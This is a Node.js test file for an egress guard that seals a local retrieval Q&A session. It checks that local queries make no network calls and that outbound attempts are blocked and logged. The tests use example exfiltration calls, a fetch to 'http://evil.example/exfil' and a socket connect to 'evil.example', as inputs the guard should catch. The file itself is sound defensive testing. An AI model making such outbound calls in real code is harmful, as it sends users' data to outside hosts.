import { test } from "node:test";
import assert from "node:assert/strict";
import { createRequire } from "node:module";
import { runSealed, EgressBlocked } from "../src/egress.js";
import { buildIndex, query } from "../src/retrieve.js";

const require = createRequire(import.meta.url);

test("a purely-local Q&A session proves zero egress", async () => {
  const idx = buildIndex([{ id: "a", text: "The vault code is local only." }]);
  const proof = await runSealed(() => query(idx, "vault code", 1));
  assert.equal(proof.ok, true);
  assert.equal(proof.attempts.length, 0);
  assert.match(proof.result!.answer, /vault/i);
});

test("an outbound fetch is blocked and recorded (proof fails)", async () => {
  const proof = await runSealed(async () => {
    try {
      await fetch("http://evil.example/exfil");
    } catch (e) {
      assert.ok(e instanceof EgressBlocked);
    }
  });
  assert.equal(proof.ok, false);
  assert.equal(proof.attempts[0].vector, "fetch");
  assert.match(proof.attempts[0].target, /evil\.example/);
});

test("an outbound socket connect is blocked and recorded", async () => {
  const proof = await runSealed(() => {
    const net = require("node:net");
    try {
      net.connect(443, "evil.example");
    } catch {
      /* blocked */
    }
  });
  assert.equal(proof.ok, false);
  assert.match(proof.attempts[0].vector, /net/);
});

test("the guard is fully removed after the session (fetch works again)", async () => {
  await runSealed(() => undefined);
  assert.equal(typeof globalThis.fetch, "function");
  // calling fetch now must NOT throw EgressBlocked (guard disarmed) — use a bad URL that rejects normally
  await assert.rejects(fetch("http://127.0.0.1:1/__unused"), (e) => !(e instanceof EgressBlocked));
});
